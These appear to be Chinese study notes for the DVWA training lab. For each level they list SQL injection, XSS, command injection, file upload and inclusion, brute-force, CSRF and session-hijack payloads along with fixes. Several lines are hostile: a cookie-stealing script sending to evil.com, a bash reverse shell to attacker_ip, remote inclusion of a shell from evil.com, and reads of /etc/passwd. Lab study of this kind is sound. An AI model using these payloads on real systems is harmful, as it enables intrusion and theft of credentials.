# DVWA 漏洞学习笔记

## 环境搭建

```bash
# 在Termux中启动DVWA
cd /path/to/dvwa
php -S 0.0.0.0:8080

# 默认登录
用户名: admin
密码: password
```

---

## SQL注入

### 低级(Low)

**漏洞**: 直接拼接SQL语句

```sql
SELECT * FROM users WHERE user = '$username' AND password = '$password'
```

**Payload**:
```
admin' OR 1=1--
```

**数据库版本查询**:
```
admin' UNION SELECT 1,VERSION(),3--
```

**获取表名**:
```
admin' UNION SELECT 1,GROUP_CONCAT(table_name),3 FROM information_schema.tables WHERE table_schema=database()--
```

**获取字段名**:
```
admin' UNION SELECT 1,GROUP_CONCAT(column_name),3 FROM information_schema.columns WHERE table_name='users'--
```

**获取数据**:
```
admin' UNION SELECT 1,GROUP_CONCAT(username,':',password),3 FROM users--
```

**修复**: 使用参数化查询

---

### 中级(Medium)

**漏洞**: 使用mysql_real_escape_string()过滤单引号，但未过滤其他字符

**Payload**:
```
admin" OR 1=1--
```

**或者使用十六进制编码**:
```
admin' OR 1=1--  -> 编码为: 0x61646D696E27204F5220313D312D2D
```

**修复**: 使用参数化查询

---

### 高级(High)

**漏洞**: 使用自定义过滤函数，过滤了部分关键词

**Payload**:
```
admin' UNION SELECT 1,2,3--
```

**或者使用大小写混合**:
```
admin' UnIoN SeLeCt 1,2,3--
```

**修复**: 使用白名单验证

---

### 盲注(Blind)

**布尔盲注**:
```
admin' AND 1=1--
admin' AND 1=2--
```

**时间盲注**:
```
admin' AND SLEEP(5)--
```

**字符逐位获取**:
```
admin' AND ASCII(SUBSTRING(DATABASE(),1,1))>97--
```

---

## XSS

### 存储型XSS

**位置**: 留言板、用户资料

**Payload**:
```html
<script>alert(document.cookie)</script>
```

**高级Payload**:
```html
<script>new Image().src="http://evil.com/steal?cookie="+document.cookie</script>
```

**修复**: HTML实体编码

---

### 反射型XSS

**位置**: URL参数

**Payload**:
```
http://dvwa/vulnerabilities/xss_r/?name=<script>alert(1)</script>
```

**绕过方法**:
```html
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>
```

**修复**: 验证输入，HTML编码输出

---

### DOM型XSS

**位置**: JavaScript操作DOM

**Payload**:
```
http://dvwa/vulnerabilities/xss_d/?default=<script>alert(1)</script>
```

**绕过方法**:
```
http://dvwa/vulnerabilities/xss_d/?default=English#<script>alert(1)</script>
```

**修复**: 使用textContent而非innerHTML

---

## 命令注入

### 低级(Low)

**漏洞**: 直接执行系统命令

**Payload**:
```
127.0.0.1; ls
127.0.0.1 && cat /etc/passwd
127.0.0.1 || cat /etc/passwd
```

**获取反弹Shell**:
```
127.0.0.1; bash -i >& /dev/tcp/attacker_ip/port 0>&1
```

**修复**: 验证输入，使用安全API

---

### 中级(Medium)

**漏洞**: 过滤了分号和&&，但未过滤其他字符

**Payload**:
```
127.0.0.1 | ls
127.0.0.1 `ls`
127.0.0.1 $(ls)
```

**修复**: 使用白名单验证命令参数

---

### 高级(High)

**漏洞**: 使用白名单验证，但可绕过

**Payload**:
```
127.0.0.1 && ls
```

**修复**: 严格白名单验证

---

## 文件上传

### 低级(Low)

**漏洞**: 未验证文件类型

**Payload**:
```
上传 test.php
内容: <?php phpinfo(); ?>
```

**路径**:
```
http://dvwa/vulnerabilities/upload/test.php
```

**修复**: 验证文件扩展名和内容类型

---

### 中级(Medium)

**漏洞**: 验证文件扩展名但可绕过

**Payload**:
```
上传 test.php5
上传 test.phtml
上传 test.php.
```

**修复**: 验证文件内容

---

### 高级(High)

**漏洞**: 使用白名单验证扩展名，但可利用文件包含

**Payload**:
```
上传 test.jpg
内容: <?php phpinfo(); ?>
```

**然后通过文件包含漏洞访问**:
```
http://dvwa/vulnerabilities/fi/?page=../../vulnerabilities/upload/test.jpg
```

**修复**: 禁止文件包含中的路径遍历

---

## 文件包含

### 本地文件包含(LFI)

**Payload**:
```
http://dvwa/vulnerabilities/fi/?page=../../etc/passwd
http://dvwa/vulnerabilities/fi/?page=../../var/log/auth.log
```

**日志注入**:
```
在登录页面输入: <?php phpinfo(); ?>
然后访问: http://dvwa/vulnerabilities/fi/?page=../../var/log/auth.log
```

**修复**: 使用白名单验证路径

---

### 远程文件包含(RFI)

**Payload**:
```
http://dvwa/vulnerabilities/fi/?page=http://evil.com/shell.php
```

**修复**: 禁止远程包含

---

## 暴力破解

**工具**: Hydra, Burp Suite, wfuzz

**Hydra命令**:
```bash
hydra -L users.txt -P pass.txt dvwa http-post-form "/login.php:username=^USER^&password=^PASS^:F=incorrect"
```

**wfuzz命令**:
```bash
wfuzz -w users.txt -w pass.txt --hc 200 http://dvwa/login.php -d "username=FUZZ&password=FUZ2Z"
```

**常见用户名**:
```
admin, root, test, user, guest
```

**常见密码**:
```
password, 123456, admin, 12345678, qwerty
```

**修复**: 账号锁定，验证码

---

## CSRF

### 普通CSRF

**场景**: 修改密码

**构造恶意页面**:
```html
<html>
<body>
<form action="http://dvwa/vulnerabilities/csrf/" method="POST">
<input type="hidden" name="password_new" value="hacked">
<input type="hidden" name="password_conf" value="hacked">
<input type="hidden" name="Change" value="Change">
</form>
<script>document.forms[0].submit()</script>
</body>
</html>
```

**修复**: 添加CSRF Token

---

### CSRF Token绕过

**场景**: Token在URL中传递

**利用方式**:
1. 获取Token
2. 在URL中传递Token
3. 构造恶意链接

**修复**: Token放在请求体中

---

## 会话劫持

### 获取Session

**方式**:
1. 通过XSS窃取Cookie
2. 通过网络嗅探获取
3. 通过猜测Session ID

**利用**:
```
修改浏览器Cookie: PHPSESSID=hacked_session_id
```

**修复**: 使用HTTPS、设置HttpOnly和Secure标志、定期更换Session

---

## 安全建议

1. 始终使用参数化查询
2. 对用户输入进行严格验证
3. 使用最小权限原则
4. 定期进行安全审计
5. 启用WAF防护
6. 使用HTTPS
7. 设置Cookie安全标志
8. 添加CSRF Token
9. 验证文件上传
10. 使用白名单验证